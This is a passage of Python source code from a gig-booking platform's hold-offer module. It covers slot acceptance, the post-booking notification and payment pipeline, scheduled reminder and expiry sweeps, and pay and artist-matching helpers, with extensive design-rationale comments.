        result = db.execute(
            text("""UPDATE gig_slots SET artist_id = :aid, status = 'booked'
                    WHERE id = :sid AND status = 'open'
                      AND NOT EXISTS (
                          SELECT 1 FROM gig_slots gs2
                          WHERE gs2.gig_id = :gid AND gs2.artist_id = :aid
                            AND gs2.id != :sid
                            AND gs2.status IN ('booked','pending_venue_approval','pending_contract','awaiting_venue_contract')
                      )"""),
            {"aid": row["artist_id"], "sid": chosen["id"], "gid": row["gig_id"]}
        )
        if result.rowcount == 0:
            db.commit()
            # Distinguish: did the slot get taken, or did this artist
            # already have another slot? Re-query to give an accurate
            # user-facing message.
            _still_open = db.execute(
                text("SELECT status FROM gig_slots WHERE id = :sid"),
                {"sid": chosen["id"]}
            ).scalar()
            if _still_open == 'open':
                return {"ok": False, "message":
                    "You already have another slot on this gig — one slot per artist per gig."}
            return {"ok": False, "message": "Someone else grabbed that slot first. Try a different one."}
        # Mark this waitlist row as no longer in flight (offer consumed)
        db.execute(
            text("""UPDATE gig_waitlist SET offer_declined = 1,
                                            offer_expires_at = CURRENT_TIMESTAMP
                    WHERE id = :wlid"""),
            {"wlid": row["wl_id"]}
        )

        # Are there still open slots? If yes, hold stays active and we
        # advance to the next artist (excluding the one who just
        # booked — they could come back via the standard search if
        # they want another slot, but the hold rotation moves on).
        # If no open slots: gig is fully booked; promote gigs.status =
        # 'booked' and clear hold_status.
        # Clear ancillary state on the parent gig so a held gig that
        # had previous radius-blast / cancellation history doesn't
        # leak that into the booking. Mirrors book_slot's behavior.
        db.execute(
            text("""UPDATE gigs
                    SET radius_blast_token = NULL,
                        last_cancelled_artist_id = NULL
                    WHERE id = :gid"""),
            {"gid": row["gig_id"]}
        )

        more_open = db.execute(
            text("SELECT COUNT(*) FROM gig_slots WHERE gig_id = :gid AND status = 'open'"),
            {"gid": row["gig_id"]}
        ).scalar()
        if more_open and more_open > 0:
            db.commit()
            logger.info(f"[HOLD] gig={row['gig_id']} artist={row['artist_id']} accepted slot={chosen['id']}; {more_open} slot(s) still open — advancing waitlist")
            _run_hold_post_book_pipeline(db, gig_id=row["gig_id"], artist_id=row["artist_id"],
                                          slot_id=int(chosen["id"]), slot=chosen,
                                          remaining_open=int(more_open))
            send_next_hold_offer(db, row["gig_id"])
            return {"ok": True, "message": "Booked! We've notified the venue.", "slot_id": int(chosen["id"])}
        else:
            db.execute(
                text("UPDATE gigs SET status = 'booked', hold_status = NULL WHERE id = :gid"),
                {"gid": row["gig_id"]}
            )
            db.commit()
            logger.info(f"[HOLD] gig={row['gig_id']} artist={row['artist_id']} accepted final slot={chosen['id']} — gig fully booked")
            _run_hold_post_book_pipeline(db, gig_id=row["gig_id"], artist_id=row["artist_id"],
                                          slot_id=int(chosen["id"]), slot=chosen,
                                          remaining_open=0)
            return {"ok": True, "message": "Booked! We've notified the venue.", "slot_id": int(chosen["id"])}

    return {"ok": False, "message": "Unknown action."}


def _run_hold_post_book_pipeline(db, gig_id: int, artist_id: int,
                                  slot_id: int, slot, remaining_open: int):
    """Run the full post-book pipeline after a Hold-offer acceptance.
    This mirrors the tail-end of book_slot in routes/gigs.py and was
    previously missing — hold acceptance left the slot booked but did
    NOT send the artist booking confirmation, did NOT create the
    transaction row for payment, did NOT fire the in-app booking
    notifications, and did NOT remove the artist from any standing
    waitlists. Result: a held gig accepted by an artist looked
    half-confirmed compared to the same gig accepted via the regular
    Book flow.

    Sequencing follows book_slot:
      1. Clear cancellation-waitlist rows (the artist booked the gig,
         not a waitlist offer).
      2. In-app notifications via notify_gig_booked (fans out across
         multi-user artist/venue entity_users).
      3. Booking confirmation emails via send_booking_emails (the
         standard artist + venue confirmation).
      4. Transaction row via _create_booking_transaction (the payment
         pipeline reads this to charge the venue's saved card and
         schedule the artist payout).

    THERE IS NO HOLD-SPECIFIC NOTICE (2026-12-01). A third step used to
    sit between 2 and 3 -- `_notify_venue_accept`, a "Hold Accepted"
    email plus its own Activity Center row -- so one acceptance gave the
    venue two emails and two rows. The owner, on both: *"Only need 1.
    don't need this one, the hold email ... the actual booked email is
    good"*, then *"activity center has two entries for this gig ... let's
    get rid of hold confirmation path if gig is booked successfully"*.

    A successful booking is a BOOKING, and `notify_gig_booked` plus
    `send_booking_emails` describe it better than the hold-flavoured
    copy did: the slot times, who pays, the distance warning, the
    free-trial disclosure and the whole WHO'S PLAYING THIS DATE table,
    with the pay read through `gig_pay.pay_text` rather than formatted
    inline with `or 0` -- which is why the removed pair printed "$0" for
    an unpriced night while the survivor printed "TBD".

    What went with it is the rotation sentence, *"the hold is moving to
    the next artist on your list"*. The booked email's own table already
    shows the remaining slot as Open, the venue hears again when the next
    act accepts, and `gig_hold`'s sweeps keep rotating either way -- so
    the fact survives, the duplicate row does not. The decline and expiry
    notices are untouched: nothing else announces those.

    Each step is try/except so a downstream failure doesn't undo
    earlier work — same defensive pattern as book_slot's tail. Logs
    loudly on failure so admin can spot + recover.
    """
    from sqlalchemy import text
    # Clear cancellation-waitlist + offer rows + activity-center notif
    try:
        db.execute(
            text("""DELETE FROM gig_waitlist
                    WHERE gig_id = :gid AND artist_id = :aid
                      AND (source IS NULL OR source = 'cancellation')"""),
            {"gid": gig_id, "aid": artist_id}
        )
        db.execute(
            text("DELETE FROM waitlist_offered WHERE gig_id = :gid AND artist_id = :aid"),
            {"gid": gig_id, "aid": artist_id}
        )
        try:
            from backend.routes.waitlist import _clear_waitlist_offer_notification as _cwon
            _cwon(db, gig_id, artist_id)
        except Exception:
            pass
        # ...and the HOLD offer's own row, for the same reason and in the
        # same breath (2026-12-01). Hooked here rather than in the token
        # handler because every accept door runs this pipeline -- the
        # token link, the one-click fast-book and `invite_to_slot`'s
        # acceptance -- so none of them can answer an offer and leave its
        # Respond link standing.
        try:
            from backend.services.notification_service import clear_actioned
            clear_actioned(db, "hold_offer", artist_id=artist_id, gig_id=gig_id)
            clear_actioned(db, "hold_offer", artist_id=artist_id,
                           gig_is_null=True)
        except Exception:
            pass
        db.commit()
    except Exception as e:
        logger.warning(f"[HOLD] waitlist cleanup on accept failed for gig={gig_id} artist={artist_id}: {e}")

    # Hydrate gig details for notify + emails (same shape book_slot uses)
    try:
        gd = db.execute(
            text("""SELECT g.date, g.title, g.artist_type, g.band_formats, g.styles,
                           v.venue_name, v.user_id as venue_user_id,
                           a.name as artist_name, a.user_id as artist_user_id,
                           g.venue_id
                    FROM gigs g
                    JOIN venues v ON g.venue_id = v.id
                    JOIN artists a ON a.id = :aid
                    WHERE g.id = :gid"""),
            {"gid": gig_id, "aid": artist_id}
        ).mappings().first()
    except Exception as e:
        logger.error(f"[HOLD] post-book pipeline hydrate failed gig={gig_id}: {e}")
        gd = None

    # In-app booking notification (multi-user aware)
    if gd:
        try:
            from backend.services.notification_service import notify_gig_booked
            _gd = dict(gd)
            _gd["start_time"] = slot.get("start_time") if slot else None
            notify_gig_booked(db, _gd, gig_id, gd["venue_id"], artist_id)
            db.commit()
        except Exception as e:
            logger.error(f"[HOLD] notify_gig_booked failed gig={gig_id}: {e}")

    # Booking confirmation emails (artist + venue) — same template the
    # normal book_slot path uses, so the artist gets the same nicely-
    # formatted Booked! email regardless of whether they came in via
    # the direct-book button or the hold-offer flow.
    try:
        from backend.services.email_dispatch import send_booking_emails
        send_booking_emails(db, gig_id, slot_id=slot_id)
    except Exception as e:
        logger.error(f"[HOLD] send_booking_emails failed gig={gig_id} slot={slot_id}: {e}")

    # Transaction row — payment pipeline needs this to fire the venue
    # charge + schedule the artist payout. Without it the booking is
    # in the calendar but no money moves. Defensive: swallow + log so
    # the booking itself isn't reverted; admin recovers via Payments
    # console (same approach as book_slot — see TXN_MISSING log tag).
    try:
        from backend.routes.gigs import _create_booking_transaction
        slot_pay_row = db.execute(
            text("SELECT pay FROM gig_slots WHERE id = :sid"), {"sid": slot_id}
        ).mappings().first()
        gig_row = db.execute(
            text("SELECT venue_id, date FROM gigs WHERE id = :gid"), {"gid": gig_id}
        ).mappings().first()
        if gig_row:
            _create_booking_transaction(
                db, gig_id, gig_row["venue_id"], artist_id,
                (slot_pay_row or {}).get("pay") or 0,
                gig_row.get("date"), slot_id=slot_id
            )
            db.commit()
    except Exception as e:
        logger.error(
            f"[HOLD][TXN_MISSING] _create_booking_transaction FAILED gig={gig_id} "
            f"artist={artist_id} slot={slot_id}. Booking + emails already landed; "
            f"admin must create the missing transaction row manually. Error: {e}",
            exc_info=True,
        )


# ──────────────────────────────────────────────────────────────────────
# Scheduler hook — runs every 10 minutes inside _scheduler_loop
# ──────────────────────────────────────────────────────────────────────


def _sweep_stale_picked_slots(db):
    """End any live offer whose picked slot cannot be taken, and tell both
    sides. Never raises: it runs first in the sweep and must not cost the
    reminders and expiries that follow it.

    2026-11-27. `venue_lineup.notify_offers_of_edit` catches the case the
    VENUE causes by editing the night, because the editor holds a
    before/after pair. This catches the rest, and the rest is most of
    them: another act books the picked slot through the blast or a direct
    booking, the venue re-types it, the slot is deleted by a door that
    takes no snapshot. In every one of those the offer was already dead --
    `respond_to_hold_offer` validates against `picked_slot_id` and refuses
    -- and nothing said so. The act learned by opening the email link,
    days later; the venue never learned at all, and its board went on
    reporting "offer out, 18 hours left" on a night nobody could take.

    Grepping every write site that could fill or re-type a slot is the
    other way to do this, and it is the way that misses one. A sweep over
    the live offers asks the question the acceptance handler asks, so a
    new door cannot escape it.

    The tradeoff, stated so it is a decision and not an accident: a venue
    that re-types a slot by mistake and fixes it two minutes later may
    find the offer already withdrawn, and has to send again with a fresh
    window. That is accepted because the offer was ALREADY unacceptable
    the moment the slot changed -- an act pressing Accept in that window
    gets a refusal it cannot act on -- and because the dominant real case
    is the permanent one, somebody else booking the slot. The venue's
    email says it can send again, and `pick` lets it re-aim the same act
    at another slot without un-picking first.

    Drafts are included, deliberately, unlike the reminder and expiry arms
    below -- those refuse to WORK a draft's rotation, which is about not
    advancing a queue on a gig nobody can see. An offer that is out is out
    whatever the gig's draft flag says, and leaving the act holding a link
    the server refuses is not a kindness.
    """
    from sqlalchemy import text
    try:
        rows = db.execute(
            text("""SELECT wl.gig_id, wl.artist_id
                      FROM gig_waitlist wl
                      JOIN gigs g ON g.id = wl.gig_id
                     WHERE wl.source = 'hold'
                       AND wl.offer_sent = 1
                       AND COALESCE(wl.offer_declined, 0) = 0
                       AND wl.picked_slot_id IS NOT NULL
                       AND wl.finalized_at IS NOT NULL
                       AND wl.offer_expires_at > CURRENT_TIMESTAMP
                       AND COALESCE(g.status, '') NOT IN
                           ('cancelled', 'deleted')""")
        ).mappings().all()
    except Exception as e:
        logger.error("[HOLD] stale-pick sweep query failed: %s", e)
        return {"withdrawn": 0, "error": str(e)}

    withdrawn = 0
    for r in rows:
        try:
            _s, _picked, why = offered_slots(db, int(r["gig_id"]),
                                             int(r["artist_id"]))
            if not why:
                continue
            from backend.services.venue_lineup import withdraw_stale_offer
            if withdraw_stale_offer(db, int(r["gig_id"]),
                                    int(r["artist_id"]), why
                                    ).get("withdrawn"):
                withdrawn += 1
        except Exception as e:
            # Per-row, the rule every loop that moves anything follows
            # here: one bad row must not skip every offer after it.
            logger.exception("[HOLD] stale-pick sweep failed gig=%s "
                             "artist=%s: %s", r["gig_id"], r["artist_id"], e)
            try:
                db.rollback()
            except Exception:
                pass
    if withdrawn:
        logger.info("[HOLD] stale-pick sweep withdrew %d offer(s)", withdrawn)
    return {"withdrawn": withdrawn, "checked": len(rows)}


def process_hold_offers(db):
    """Two responsibilities per tick:
      1. Send the 12h reminder for any active offer that passed the
         half-way mark and hasn't been reminded yet.
      2. Expire any offer past offer_expires_at, mark declined,
         advance to next artist on the waitlist.

    Series-aware (Jul 2026 audit REDs #2, #3): a series hold stamps the
    same `offer_token` across every gig in the series. We group by
    `(offer_token, artist_id)` so one bundled offer fires one reminder
    and one expiry decline — not N for a 26-week series. Advancement
    runs through `_advance_series_bucket_for_artist` for series rows
    and `send_next_hold_offer` for per-gig rows.
    """
    from sqlalchemy import text
    # 0. An offer whose picked slot can no longer be taken. FIRST, so a
    #    dead offer is not reminded about on its way out.
    _sweep_stale_picked_slots(db)
    # One rule, one place: the draft predicate comes from
    # `gig_visibility.published_sql`, not written out -- what
    # `tests/test_draft_gigs.py::test_the_rule_is_defined_once` enforces.
    from backend.services.gig_visibility import published_sql as _gv_ps
    _gv_pub_hold = _gv_ps('g')
    # 1. Reminders. Group reminders by (offer_token, artist_id) so a
    #    series offer triggers ONE reminder email (not 26 for a 26-week
    #    series). Per-gig offers each have a unique token so they
    #    behave the same as before.
    # Audit fix #20: pull eligible candidates without SQLite-only
    # datetime() math; apply the "50% of window has elapsed" filter
    # in Python so this works on both SQLite and Postgres.
    from datetime import datetime as _dt, timedelta as _td
    _now = _dt.utcnow()
    raw_reminders = db.execute(
        text(f"""SELECT wl.offer_token, wl.artist_id,
                       MIN(wl.gig_id) as gig_id,
                       MIN(wl.offer_sent_at) as offer_sent_at,
                       MIN(wl.offer_expires_at) as offer_expires_at,
                       MAX(g.hold_offer_window_hours) as hold_offer_window_hours,
                       MAX(g.recurring_group_id) as recurring_group_id,
                       -- 2026-11-25: what makes an offer a SERIES offer is
                       -- that one token was written across several gigs
                       -- (`_send_next_series_offer_for_type` mints one and
                       -- stamps every row in the group). `recurring_group_id`
                       -- alone is the gig's shape, not the offer's -- and a
                       -- line-up offer on one night of a weekly residency has
                       -- it too. See `is_series` below.
                       MIN(CASE WHEN wl.finalized_at IS NULL
                                THEN 0 ELSE 1 END) as all_finalized,
                       COUNT(DISTINCT wl.gig_id) as token_gig_count
                FROM gig_waitlist wl
                JOIN gigs g ON g.id = wl.gig_id
                WHERE wl.source = 'hold'
                  -- 2026-11-20: a draft's hold must not be WORKED, not
                  -- just not started. Once an offer was in flight on an
                  -- unpublished gig this sweep sent the 12-hour reminder,
                  -- then on expiry auto-declined and advanced to the next
                  -- act with another email -- indefinitely, for a gig
                  -- none of them can see. Deferring the kickoff closes
                  -- the front door; this closes the one the sweep opens
                  -- every hour.
                  {_gv_pub_hold}
                  AND wl.offer_sent = 1
                  AND wl.offer_declined = 0
                  AND wl.reminder_sent_at IS NULL
                  AND wl.offer_expires_at > CURRENT_TIMESTAMP
                  AND COALESCE(g.hold_email_artists, 1) = 1
                GROUP BY wl.offer_token, wl.artist_id""")
    ).mappings().all()
    reminders = []
    for _r in raw_reminders:
        try:
            _sent = _dt.strptime(
                str(_r["offer_sent_at"]).replace("T"," ").split(".")[0],
                "%Y-%m-%d %H:%M:%S"
            )
            # Halfway through THIS offer's own window, not the gig's
            # stored one (2026-11-24). `venue_lineup.finalize` takes a
            # per-send window -- the owner asked for it: *"24 hours is too
            # fast. the user might be ok with 2 weeks!"* -- and writes it
            # into `offer_expires_at` WITHOUT touching
            # `gigs.hold_offer_window_hours`, deliberately, since the
            # choice is per send. So a 7-day offer on a gig still carrying
            # the 24-hour default was getting its "halfway" nudge at hour
            # 12 of 168, and then never again: `reminder_sent_at` is set,
            # so the real midpoint passes in silence.
            #
            # The row's own two timestamps are the only truthful source
            # for an offer's midpoint. The gig's column stays as the
            # fallback for a row with no expiry at all, which the schema
            # permits.
            _exp = None
            try:
                _exp = _dt.strptime(
                    str(_r["offer_expires_at"]).replace("T", " ").split(".")[0],
                    "%Y-%m-%d %H:%M:%S")
            except Exception:
                _exp = None
            if _exp and _exp > _sent:
                _half = _sent + (_exp - _sent) / 2
            else:
                _win_h = int(_r["hold_offer_window_hours"] or 24)
                _half = _sent + _td(hours=_win_h / 2)
            if _now >= _half:
                reminders.append(_r)
        except Exception:
            pass
    for r in reminders:
        try:
            is_series = _offer_is_series(r)
            if is_series:
                # Series: send ONE bundled reminder using the series
                # email helper (lists every eligible gig). Mark every
                # row in the group with reminder_sent_at so we don't
                # re-fire next tick.
                _send_series_hold_offer_email(
                    db, recurring_group_id=r["recurring_group_id"],
                    artist_id=r["artist_id"], token=r["offer_token"],
                    is_reminder=True,
                )
            else:
                _send_hold_offer_email(db, gig_id=r["gig_id"],
                                       artist_id=r["artist_id"],
                                       token=r["offer_token"],
                                       is_reminder=True)
            # Mark ALL the rows for this group as reminded
            db.execute(
                text("""UPDATE gig_waitlist SET reminder_sent_at = CURRENT_TIMESTAMP
                        WHERE offer_token = :tok AND source = 'hold'
                          AND reminder_sent_at IS NULL"""),
                {"tok": r["offer_token"]}
            )
            db.commit()
        except Exception as e:
            logger.warning(f"[HOLD] reminder send failed token={r['offer_token'][:8]}: {e}")

    # 2. Expirations. Group by token — series offers expire as one unit.
    # Columns must be table-qualified — `gigs.artist_id` (single-slot
    # winner) collides with `gig_waitlist.artist_id` and SQLite rejects
    # the unqualified SELECT. Same shape as the reminder query above.
    expired = db.execute(
        text(f"""SELECT wl.offer_token, wl.artist_id,
                       MIN(wl.gig_id) as gig_id,
                       MAX(g.recurring_group_id) as recurring_group_id,
                       MIN(CASE WHEN wl.finalized_at IS NULL
                                THEN 0 ELSE 1 END) as all_finalized,
                       COUNT(DISTINCT wl.gig_id) as token_gig_count
                FROM gig_waitlist wl
                JOIN gigs g ON g.id = wl.gig_id
                WHERE wl.source = 'hold'
                  -- 2026-11-20: a draft's hold must not be WORKED, not
                  -- just not started. Once an offer was in flight on an
                  -- unpublished gig this sweep sent the 12-hour reminder,
                  -- then on expiry auto-declined and advanced to the next
                  -- act with another email -- indefinitely, for a gig
                  -- none of them can see. Deferring the kickoff closes
                  -- the front door; this closes the one the sweep opens
                  -- every hour.
                  {_gv_pub_hold}
                  AND wl.offer_sent = 1
                  AND wl.offer_declined = 0
                  AND wl.offer_expires_at <= CURRENT_TIMESTAMP
                GROUP BY wl.offer_token, wl.artist_id""")
    ).mappings().all()
    advanced_gigs = set()
    for r in expired:
        is_series = _offer_is_series(r)
        # Mark every row sharing this token as declined in one shot.
        db.execute(
            text("""UPDATE gig_waitlist SET offer_declined = 1
                    WHERE offer_token = :tok AND source = 'hold'
                      AND offer_declined = 0"""),
            {"tok": r["offer_token"]}
        )
        db.commit()
        # The prompt goes with the offer (2026-12-01). An expired offer is
        # answered by the clock, and the act was left a "Respond to this
        # offer" link for a window that had shut. Scoped by the offer's own
        # shape: a series offer carries no `gig_id`.
        try:
            from backend.services.notification_service import clear_actioned
            clear_actioned(db, "hold_offer", artist_id=r["artist_id"],
                           gig_id=None if is_series else r["gig_id"],
                           gig_is_null=is_series)
        except Exception as _ce:
            logger.warning("[HOLD] offer expired but its notification "
                           "stayed: %s", _ce)
        logger.info(
            f"[HOLD] {'series' if is_series else 'per-gig'} offer expired "
            f"token={r['offer_token'][:8]} artist={r['artist_id']} — advancing"
        )
        # Venue notification — ONE per offer (not N).
        # YELLOW #2 audit: series uses series-aware wording.
        try:
            if is_series:
                _notify_venue_decline_series(db,
                    recurring_group_id=r["recurring_group_id"],
                    artist_id=r["artist_id"], reason="expired")
            else:
                _notify_venue_decline(db, gig_id=r["gig_id"], artist_id=r["artist_id"],
                                      reason="expired")
        except Exception as _ne:
            logger.warning(f"[HOLD] expiry notify-venue failed: {_ne}")
        # Advance.
        if is_series:
            _advance_series_bucket_for_artist(db, r["recurring_group_id"], r["artist_id"])
        else:
            if r["gig_id"] not in advanced_gigs:
                send_next_hold_offer(db, r["gig_id"])
                advanced_gigs.add(r["gig_id"])


# ──────────────────────────────────────────────────────────────────────
# Internals
# ──────────────────────────────────────────────────────────────────────


def _effective_pay_for_artist(db, slot, venue_id: int, artist_id: int):
    """Return the effective pay this artist should see for this slot.

    Rule (Jun 2026):
      - Flat slot → effective pay = max(slot.pay, override). Flat slots
                    ALWAYS honor the override.
      - Door slot → effective guarantee = max(guarantee_cents/100, override)
                    ONLY when `slot.apply_override = 1`. Default is 0
                    (ignore — guarantee floor is final). Venue opts in
                    per slot via a checkbox on the door config UI.
                    Door% always stays as published.

    Override only counts when the `preferred_artists` row is `status='approved'`.

    For door slots this returns the EFFECTIVE GUARANTEE dollars (caller
    renders as "$X + Y% door"). For flat slots it returns the effective
    flat pay. Either way: a scalar dollar amount.
    """
    is_door = (slot.get("deal_type") or "flat").lower() == "door"
    if is_door:
        base = float(slot.get("guarantee_cents") or 0) / 100.0
        # Door + apply_override=0 → no override application, return guarantee as-is.
        if not int(slot.get("apply_override") or 0):
            return base
    else:
        base = float(slot.get("pay") or 0)
    if not artist_id or not venue_id:
        return base
    try:
        from sqlalchemy import text as _t
        row = db.execute(
            _t("""SELECT pay_dollars_override, pay_cents_override
                  FROM preferred_artists
                  WHERE venue_id = :vid AND artist_id = :aid AND status='approved'"""),
            {"vid": venue_id, "aid": artist_id}
        ).mappings().first()
        if row and row.get("pay_dollars_override") is not None:
            override = float(row["pay_dollars_override"]) + float(row.get("pay_cents_override") or 0) / 100.0
            if override > base:
                return override
    except Exception:
        pass
    return base


def effective_pay_or_none(db, slot, venue_id: int, artist_id: int, gig=None):
    """`_effective_pay_for_artist`'s three-state twin: None means TBD.

    DISPLAY ONLY, exactly like `gig_pay.flat_cents_or_none`, and for the
    same reason that function gives: `_effective_pay_for_artist` ends in
    `float(slot.pay or 0)` and CANNOT change, because the booking write
    and the charge both call it and a None there would reach a Stripe
    amount. So the distinction lives in a separate function that nothing
    near money calls.

    2026-12-02, the owner, on the artist banner's Book confirmation:
    *"popup shows Book this slot? Slot 2 - 9:00 PM - 11:00 PM at The
    Aztec Shawnee Theater on 2026-12-03 for $0.00 ... pay should be
    TBD"*.

    THE FOURTH REPORT OF "$0 SHOULD BE TBD", AND THE FIRST ONE WHOSE
    CAUSE IS HERE. The three earlier fixes were all made downstream --
    `gig-modal.js:_payStr`, `hold-offers-banner.js:payStr` and the
    `/hold/respond/{token}` picker's `gig_pay.pay_text` -- and every one
    of them is written correctly and was INERT, because each asks "is
    this None?" of a value this function had already turned into 0.0.
    The picker's is the clearest: it reads
    `s["effective_pay"] if ... is not None else s["pay"]`, and the guard
    can never fire. A fix that cannot observe the state it was written
    for looks perfectly correct in the file and changes nothing on
    screen -- the same shape as a stale `?v=` or a rule a later
    declaration outranks.

    The rules:

      * A DOOR slot always returns a number. A door deal with no
        guarantee really is "$0 + Y% door" -- the absent value is a
        stated term, not an unanswered question, which is why
        `gig-modal.js` keeps its `|| 0` on that branch on purpose.
      * A FLAT slot returns None when neither the slot nor the gig states
        a figure -- UNLESS an approved per-artist override states one, in
        which case the override IS the answer and comes back as a number.

    `gig` is the gig row, for the slot-then-gig fallback
    `flat_cents_or_none` implements; pass it where the caller has it. A
    caller that omits it only loses the gig-level fallback, so a slot
    with no figure on a priced gig would read TBD -- which is why the
    hold-offers feed had to add `g.pay` to its SELECT. Missing a SELECT
    is the worse failure here (CLAUDE.md): `.get()` answers None and
    None reads as "nobody priced it".

    NOT the hold-offer EMAIL's answer. `_slot_pay_cell` consults the pay
    LADDER through `quote_for_artist` as well, which is more than this
    does, and it already renders TBD correctly.
    """
    from backend.services import gig_pay as _gp
    if (slot.get("deal_type") or "flat").lower() == "door":
        return _effective_pay_for_artist(db, slot, venue_id, artist_id)

    # The FLAT base, slot-then-gig, three states intact. Asked of
    # `flat_cents_or_none` rather than taken from
    # `_effective_pay_for_artist`, which reads `slot["pay"]` ALONE --
    # so a slot with no figure of its own, on a gig that has one,
    # quoted $0.00 rather than the gig's price. That is an older bug
    # than the one this function was written for, and it surfaced the
    # moment the three states were pulled apart and the cases could be
    # told from each other.
    cents = _gp.flat_cents_or_none(dict(gig or {}), dict(slot))
    base = None if cents is None else cents / 100.0

    # The approved per-artist override, applied as a MAX -- through the
    # real helper with the resolved base fed into it, NOT a second copy
    # of its `preferred_artists` query. A local copy of a rule is correct
    # exactly until the real one is tightened (CLAUDE.md).
    probe = dict(slot)
    probe["pay"] = base
    eff = _effective_pay_for_artist(db, probe, venue_id, artist_id)
    if base is None:
        # Nothing states a figure, so only an override can. `eff` is
        # that override, or the 0.0 the old helper floors a None to --
        # and a floor is not an answer.
        return eff if eff else None
    return eff


def _list_open_hold_slots(db, gig_id: int):
    """Return the list of currently-open slots on this gig as dicts
    with id, slot_number, start_time, end_time, pay + deal info (so
    door-deal slots render correctly in the artist's banner / modal)
    + type fields for the match filter."""
    from sqlalchemy import text
    return db.execute(
        text("""SELECT id, slot_number, start_time, end_time, pay,
                       deal_type, door_pct, guarantee_cents,
                       COALESCE(apply_override, 0) as apply_override,
                       artist_type, band_formats, styles,
                       -- 2026-11-20: `_artist_matches_slot` reads this, and
                       -- without it in the projection `.get()` returned None,
                       -- so the gate never applied and the hold path ignored
                       -- a venue's equipment requirement outright. Every
                       -- sibling matcher selects it (scheduler.py x3,
                       -- open_gig_digest, gig_reminders); this was the one
                       -- that did not. No slot has ever set the flag, which
                       -- is why it never showed.
                       COALESCE(requires_equipment, 0) AS requires_equipment,
                       pay_solo, pay_duo, pay_trio, pay_full_band
                FROM gig_slots WHERE gig_id = :gid AND status = 'open'
                ORDER BY slot_number ASC"""),
        {"gid": gig_id}
    ).mappings().all()


def _csv_set(s):
    """CSV-or-semicolon-separated string → set of tokens (lowercased
    for case-insensitive compare). Used by _artist_matches_slot to
    match the frontend's _csvSet behavior."""
    if not s:
        return set()
    return {t.strip().lower() for t in str(s).replace(";", ",").split(",") if t.strip()}


_MC_TYPES = {"open mic mc", "karaoke mc"}


def _artist_matches_slot(artist_row, slot_row) -> bool:
    """Mirror of the frontend _artistMatchesSlot. An artist can only
    book a slot when:
      - slot.artist_type is set AND artist.artist_type equals it
      - if slot specifies band_formats, artist has at least one overlap
        (band_formats only apply to Live Band — MC types skip this)
      - if slot specifies styles, artist has at least one overlap
        (styles skipped for MC types per Jul 1 2026 product decision)
      - if slot.requires_equipment=1, artist.has_own_equipment must be
        true (per Jul 1 2026 MC-type equipment gate)
    Used to filter the open-slot list on hold respond so a DJ artist
    offered a multi-slot gig with a DJ slot + a Live Band slot only
    sees the DJ slot as bookable."""
    if not artist_row or not slot_row:
        return False
    s_type = (slot_row.get("artist_type") or "").strip()
    a_type = (artist_row.get("artist_type") or "").strip()
    if not s_type or not a_type:
        return False
    if s_type != a_type:
        return False
    # MC types have no band_formats / styles axis (per Jul 1 2026 spec).
    _is_mc = s_type.lower() in _MC_TYPES
    if not _is_mc:
        slot_fmt = _csv_set(slot_row.get("band_formats"))
        if slot_fmt:
            if not (slot_fmt & _csv_set(artist_row.get("band_formats"))):
                return False
        slot_styles = _csv_set(slot_row.get("styles"))
        if slot_styles:
            if not (slot_styles & _csv_set(artist_row.get("styles"))):
                return False
    # Equipment gate — venue set requires_equipment=1 → artist must have
    # opted in via artist.has_own_equipment. Treat NULL / 0 as no filter.
    _req = slot_row.get("requires_equipment")
    if _req in (1, True, "1", "true", "True"):
        _has = artist_row.get("has_own_equipment")
        if _has not in (1, True, "1", "true", "True"):
            return False
    return True


def _list_matching_open_slots(db, gig_id: int, artist_id: int):
    """Filter _list_open_hold_slots to only slots the artist matches.
    Pulls the artist's profile fields and runs each slot through
    _artist_matches_slot. Returns the list (possibly empty)."""
    from sqlalchemy import text
    artist = db.execute(
        text("""SELECT id, artist_type, band_formats, styles,
                       -- The other half of the same gate; see
                       -- `_list_open_hold_slots`.
                       COALESCE(has_own_equipment, 0) AS has_own_equipment
                FROM artists WHERE id = :aid"""),
        {"aid": artist_id}
    ).mappings().first()
    open_slots = _list_open_hold_slots(db, gig_id)
    return [s for s in open_slots if _artist_matches_slot(artist, dict(s))]


def offered_slots(db, gig_id: int, artist_id: int, token=None):
    """Which slots is this artist ACTUALLY being offered?

    `_list_matching_open_slots` answers a different question -- which slots
    COULD this act play -- and on a line-up offer that is not the same
    thing. `venue_lineup.pick` records the slot the venue chose in
    `gig_waitlist.picked_slot_id`, `finalize` carries it, and
    `respond_to_hold_offer` enforces it: an act accepting any other slot is
    refused.

    Four surfaces ask this and until 2026-11-25 only ONE of them narrowed
    to the pick -- the offer email. The artist's Pending Offers banner, the
    email-link picker page and the gig modal's Pending Offer panel all ran
    the type filter alone, so on a night with two Live Band slots the venue
    picked slot 2 and the act was shown a Book button on both. The email
    said slot 2 and the screens said either; taking the other one hit
    `respond_to_hold_offer`'s refusal, whose advice is *"open the link in
    your email again"* -- back to a page that offered both. A venue's
    decision is not a suggestion, and nothing here may present it as one.

    Returns `(slots, picked_slot_id, unavailable)`. `picked_slot_id` is
    None on a rotation hold ("you are next, choose a slot"), which is the
    other kind of `source='hold'` row and is deliberately untouched.
    `unavailable` is None or one of three reasons, and with any of them
    `slots` is empty, because the one slot on offer cannot be taken and
    the others were never offered:

      * `"filled"`  -- the slot row is still there and is no longer open.
                       Somebody else is playing it.
      * `"retyped"` -- still open, but the act no longer matches it.
      * `"gone"`    -- there is no such slot row at all.

    `"gone"` is split out from `"filled"` because the two carry opposite
    news and the wrong one was being mailed (2026-11-27). `update_gig`
    DELETEs every open slot and re-INSERTs it on every save, so a live
    offer whose pick was not re-aimed points at a row that does not
    exist -- and every surface here told the act *"the slot you were
    offered has already been filled"*, of a slot nobody had taken, on a
    night the venue had merely re-timed. Nothing was filled, and the
    sentence sends the act away from a date that is still theirs.
    `venue_lineup.repoint_live_offers` is what keeps a pick aimed; this
    reason is what the remaining cases say honestly.
    """
    from sqlalchemy import text as _t
    picked = None
    try:
        if token:
            picked = db.execute(
                _t("""SELECT picked_slot_id FROM gig_waitlist
                       WHERE offer_token = :tok AND source = 'hold'
                       LIMIT 1"""), {"tok": token}).scalar()
        else:
            picked = db.execute(
                _t("""SELECT picked_slot_id FROM gig_waitlist
                       WHERE gig_id = :g AND artist_id = :a
                         AND source = 'hold' LIMIT 1"""),
                {"g": gig_id, "a": artist_id}).scalar()
    except Exception as _e:
        # Same direction the email has always failed: log and fall back to
        # the type filter. A pick that cannot be read must not empty a
        # screen -- an act shown nothing has no way to accept at all.
        logger.warning("[HOLD] picked-slot lookup failed on gig=%s "
                       "artist=%s: %s", gig_id, artist_id, _e)
        picked = None

